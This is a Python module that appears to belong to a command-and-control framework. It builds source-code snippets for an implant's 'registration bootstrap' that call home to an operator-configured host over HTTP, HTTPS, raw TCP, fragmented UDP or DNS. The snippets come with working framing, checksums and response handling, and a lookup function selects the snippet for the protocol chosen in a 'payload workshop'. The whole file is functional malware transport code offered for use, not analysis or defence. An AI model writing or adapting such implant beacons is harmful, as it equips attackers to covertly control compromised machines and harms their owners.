from __future__ import annotations

from .implant_transports import DNS_CLIENT_CORE, TLS_CLIENT_HELPER_SOURCE

# Protocol snippets injected into the registration bootstrap. Only the
# protocol selected in the payload workshop is embedded initially.

HTTP_SOURCE = r'''def _onboard_http(outer):
    path = str(CONFIG.get("http_path") or "/poll")
    url = "http://%s:%s%s" % (CONFIG["host"], int(CONFIG["port"]), path)
    request = urllib.request.Request(url, data=json.dumps(outer).encode("utf-8"), headers={"Content-Type": "application/json"}, method="POST")
    with urllib.request.urlopen(request, timeout=30) as response:
        return json.loads(response.read().decode("utf-8"))
_ONBOARD_TRANSPORTS["http"] = _onboard_http
'''

HTTPS_SOURCE = TLS_CLIENT_HELPER_SOURCE + r'''
def _onboard_https(outer):
    path = str(CONFIG.get("http_path") or "/poll")
    url = "https://%s:%s%s" % (CONFIG["host"], int(CONFIG["port"]), path)
    request = urllib.request.Request(url, data=json.dumps(outer).encode("utf-8"), headers={"Content-Type": "application/json"}, method="POST")
    with _tls_urlopen(request, timeout=30) as response:
        return json.loads(response.read().decode("utf-8"))
_ONBOARD_TRANSPORTS["https"] = _onboard_https
'''


TCP_SOURCE = 'def _onboard_tcp(outer):\n    body = json.dumps(outer).encode("utf-8")\n    with socket.create_connection((CONFIG["host"], int(CONFIG["port"])), timeout=30) as sock:\n        sock.sendall(struct.pack(">I", len(body)) + body)\n        header = b""\n        while len(header) < 4:\n            part = sock.recv(4 - len(header))\n            if not part:\n                raise ConnectionError("connection closed")\n            header += part\n        length = struct.unpack(">I", header)[0]\n        data = b""\n        while len(data) < length:\n            part = sock.recv(length - len(data))\n            if not part:\n                raise ConnectionError("connection closed")\n            data += part\n        return json.loads(data.decode("utf-8"))\n_ONBOARD_TRANSPORTS["tcp"] = _onboard_tcp\n'

UDP_SOURCE = 'def _udp_fragments(raw, kind, message_id=None):\n    message_id = message_id or secrets.token_hex(12)\n    digest = hashlib.sha256(raw).hexdigest()\n    total = max(1, (len(raw) + UDP_CHUNK_BYTES - 1) // UDP_CHUNK_BYTES)\n    packets = []\n    for index in range(total):\n        chunk = raw[index * UDP_CHUNK_BYTES:(index + 1) * UDP_CHUNK_BYTES]\n        packet = {\n            "v": 1, "t": kind, "m": message_id, "i": index, "n": total,\n            "h": digest, "c": f"{zlib.crc32(chunk) & 0xffffffff:08x}",\n            "d": base64.b64encode(chunk).decode("ascii"),\n        }\n        packets.append(json.dumps(packet, ensure_ascii=False, separators=(",", ":")).encode("utf-8"))\n    return packets\n\n\ndef _onboard_udp(outer):\n    body = json.dumps(outer, ensure_ascii=False).encode("utf-8")\n    pieces = _udp_fragments(body, "req")\n    with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as sock:\n        try:\n            sock.setsockopt(socket.SOL_SOCKET, socket.SO_RCVBUF, 4 * 1024 * 1024)\n        except Exception:\n            pass\n        sock.settimeout(0.25)\n        for piece in pieces:\n            sock.sendto(piece, (CONFIG["host"], int(CONFIG["port"])))\n        deadline = time.time() + 3.0\n        message_id = ""\n        total = 0\n        chunks = {}\n        digest = ""\n        while time.time() < deadline:\n            try:\n                data, _ = sock.recvfrom(65535)\n            except socket.timeout:\n                continue\n            try:\n                packet = json.loads(data.decode("utf-8"))\n            except Exception:\n                continue\n            if packet.get("v") != 1:\n                if "data" in packet:\n                    return packet\n                continue\n            if packet.get("t") != "resp":\n                continue\n            try:\n                index = int(packet.get("i", 0)); count = int(packet.get("n", 1))\n                chunk = base64.b64decode(packet.get("d", ""))\n            except Exception:\n                continue\n            if not message_id:\n                message_id = str(packet.get("m", "")); total = count; digest = str(packet.get("h", ""))\n            if message_id != str(packet.get("m", "")) or count != total:\n                continue\n            if packet.get("c") and packet.get("c") != f"{zlib.crc32(chunk) & 0xffffffff:08x}":\n                continue\n            chunks[index] = chunk\n            if len(chunks) == total:\n                raw = b"".join(chunks[i] for i in range(total))\n                if digest and hashlib.sha256(raw).hexdigest() != digest:\n                    raise RuntimeError("UDP checksum mismatch")\n                return json.loads(raw.decode("utf-8"))\n        raise TimeoutError("UDP onboarding timeout")\n\n\ndef _encode_dns_name(name):\n    out = b""\n    for part in name.split("."):\n        if part:\n            raw = part.encode("ascii")\n            out += bytes([len(raw)]) + raw\n    return out + b"\\x00"\n_ONBOARD_TRANSPORTS["udp"] = _onboard_udp\n'

DNS_SOURCE = DNS_CLIENT_CORE + r'''

def _onboard_dns(outer):
    return _dns_exchange(outer)
_ONBOARD_TRANSPORTS["dns"] = _onboard_dns
'''


ONBOARD_TRANSPORT_SOURCES = {
    "http": HTTP_SOURCE,
    "https": HTTPS_SOURCE,
    "tcp": TCP_SOURCE,
    "udp": UDP_SOURCE,
    "dns": DNS_SOURCE,
}


def get_onboarding_transport_source(protocol: str) -> str:
    try:
        return ONBOARD_TRANSPORT_SOURCES[str(protocol).lower()]
    except KeyError as exc:
        raise ValueError(f"unsupported onboarding protocol: {protocol}") from exc
